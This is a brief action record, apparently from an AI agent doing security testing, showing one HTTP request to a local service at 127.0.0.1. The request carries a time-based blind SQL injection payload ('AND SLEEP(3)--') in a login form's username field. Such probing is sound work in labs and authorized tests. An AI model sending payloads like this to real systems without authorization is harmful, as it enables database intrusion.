# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, check response time for sleep payload","directly_call_identifier":"sqli_time_blind_test","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","post-params":"username=test' AND SLEEP(3)-- \u0026password=test","redirect-times":0,"show-request":"no","timeout":15,"url":"http://127.0.0.1:32810/"}}
```

